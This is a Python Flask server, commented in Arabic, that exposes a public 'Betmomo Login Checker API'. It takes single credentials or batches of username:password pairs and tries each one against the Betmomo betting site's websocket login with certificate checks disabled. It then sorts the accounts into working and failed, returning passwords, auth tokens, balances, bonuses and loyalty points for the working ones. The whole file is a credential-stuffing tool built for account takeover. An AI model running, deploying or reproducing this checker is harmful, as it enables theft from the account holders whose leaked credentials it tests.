#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Betmomo Login Checker API - نسخة السيرفر العام
"""

from flask import Flask, request, jsonify
from flask_cors import CORS
import asyncio
import json
import time
import ssl
import websockets
from datetime import datetime
import os

app = Flask(__name__)
CORS(app)  # يسمح لأي موقع باستخدام الـ API

# ============================================================
# دوال Betmomo (نفس الكود السابق)
# ============================================================

class BetmomoAPI:
    def __init__(self):
        self.ws_url = "wss://eu-swarm-newm.betmomo.com/socket.io/?EIO=4&transport=websocket"
        self.ws = None
        self.rid_counter = 0
    
    def _generate_rid(self, prefix="req"):
        self.rid_counter += 1
        return f"{prefix}_{int(time.time()*1000)}_{self.rid_counter}"
    
    async def connect(self):
        try:
            ssl_context = ssl.create_default_context()
            ssl_context.check_hostname = False
            ssl_context.verify_mode = ssl.CERT_NONE
            
            self.ws = await websockets.connect(
                self.ws_url,
                ssl=ssl_context,
                ping_interval=20,
                ping_timeout=10
            )
            return True
        except Exception as e:
            return False
    
    async def send_request(self, command, params=None, rid=None):
        if rid is None:
            rid = self._generate_rid(command)
        data = {"command": command, "params": params or {}, "rid": rid}
        
        try:
            await self.ws.send(json.dumps(data))
        except Exception as e:
            return {"code": -1, "error": str(e)}
        
        try:
            response = await asyncio.wait_for(self.ws.recv(), timeout=15)
            try:
                return json.loads(response)
            except:
                return {"code": -1, "error": "invalid_response"}
        except asyncio.TimeoutError:
            return {"code": -1, "error": "timeout"}
        except Exception as e:
            return {"code": -1, "error": str(e)}
    
    async def login(self, username, password):
        session = await self.send_request("request_session", {
            "language": "eng",
            "site_id": 211,
            "source": 42,
            "release_date": datetime.now().isoformat()
        })
        
        if session.get('code') != 0:
            return {"success": False, "error": "session_failed", "code": session.get('code')}
        
        login = await self.send_request("login", {
            "username": username,
            "password": password,
            "remember": True
        })
        
        if login.get('code') != 0:
            return {"success": False, "error": login.get('msg', 'login_failed'), "code": login.get('code')}
        
        auth_token = login.get('data', {}).get('auth_token')
        if not auth_token:
            return {"success": False, "error": "no_auth_token"}
        
        user_info = await self.send_request("get_user_info", {"auth_token": auth_token})
        balance = await self.send_request("get_balance", {"auth_token": auth_token})
        loyalty = await self.send_request("get_loyalty_points", {"auth_token": auth_token})
        
        return {
            "success": True,
            "username": username,
            "password": password,
            "auth_token": auth_token,
            "user_info": user_info.get('data', {}),
            "balance": balance.get('data', {}),
            "loyalty": loyalty.get('data', {})
        }
    
    async def close(self):
        if self.ws:
            await self.ws.close()
    
    async def check_single(self, username, password):
        connected = await self.connect()
        if not connected:
            return {"success": False, "error": "connection_failed"}
        
        result = await self.login(username, password)
        await self.close()
        return result

def run_async(coro):
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)
    try:
        return loop.run_until_complete(coro)
    finally:
        loop.close()

# ============================================================
# الـ Endpoints
# ============================================================

@app.route('/')
def home():
    return jsonify({
        "name": "Betmomo Login Checker API",
        "version": "1.0.0",
        "status": "online",
        "server": "Public",
        "endpoints": {
            "/": "هذه الصفحة",
            "/check": "POST - فحص حساب واحد",
            "/batch": "POST - فحص مجموعة حسابات",
            "/status": "GET - حالة الخدمة"
        },
        "usage": {
            "check": {
                "method": "POST",
                "body": '{"username": "user", "password": "pass"}'
            },
            "batch": {
                "method": "POST",
                "body": '{"accounts": ["user1:pass1", "user2:pass2"], "delay": 1.5}'
            }
        }
    })

@app.route('/check', methods=['POST'])
def check_single():
    try:
        data = request.get_json()
        username = data.get('username')
        password = data.get('password')
        
        if not username or not password:
            return jsonify({"error": "username and password required"}), 400
        
        api = BetmomoAPI()
        result = run_async(api.check_single(username, password))
        
        return jsonify({
            "success": True,
            "result": result,
            "timestamp": datetime.now().isoformat()
        })
        
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route('/batch', methods=['POST'])
def check_batch():
    try:
        data = request.get_json()
        accounts = data.get('accounts', [])
        delay = data.get('delay', 1.0)
        
        if not accounts:
            return jsonify({"error": "accounts list required"}), 400
        
        results = {"working": [], "failed": [], "total": len(accounts)}
        
        for i, account in enumerate(accounts):
            if ':' not in account:
                results["failed"].append({"account": account, "error": "invalid_format"})
                continue
            
            username, password = account.split(':', 1)
            username = username.strip()
            password = password.strip()
            
            api = BetmomoAPI()
            result = run_async(api.check_single(username, password))
            
            if result.get('success'):
                results["working"].append({
                    "username": username,
                    "password": password,
                    "balance": result.get('balance', {}).get('balance', '0'),
                    "currency": result.get('balance', {}).get('currency', 'CFA'),
                    "bonus": result.get('balance', {}).get('bonus', '0'),
                    "user_id": result.get('user_info', {}).get('user_id', 'غير معروف'),
                    "full_name": result.get('user_info', {}).get('username', username),
                    "loyalty": result.get('loyalty', {}).get('points', '0'),
                    "auth_token": result.get('auth_token', '')
                })
            else:
                results["failed"].append({
                    "account": account,
                    "error": result.get('error', 'unknown'),
                    "code": result.get('code', '')
                })
            
            if i < len(accounts) - 1:
                time.sleep(delay)
        
        return jsonify({
            "success": True,
            "results": results,
            "timestamp": datetime.now().isoformat()
        })
        
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route('/status')
def status():
    return jsonify({
        "status": "online",
        "timestamp": datetime.now().isoformat(),
        "version": "1.0.0"
    })

# ============================================================
# التشغيل
# ============================================================

if __name__ == "__main__":
    port = int(os.environ.get('PORT', 5000))
    print("=" * 60)
    print("🔥 Betmomo Login Checker API - Public Server")
    print("=" * 60)
    print(f"\n🚀 تشغيل على http://0.0.0.0:{port}")
    print("\n📌 الـ Endpoints:")
    print("   GET  /")
    print("   POST /check")
    print("   POST /batch")
    print("   GET  /status")
    print("=" * 60)
    
    app.run(host='0.0.0.0', port=port, debug=False)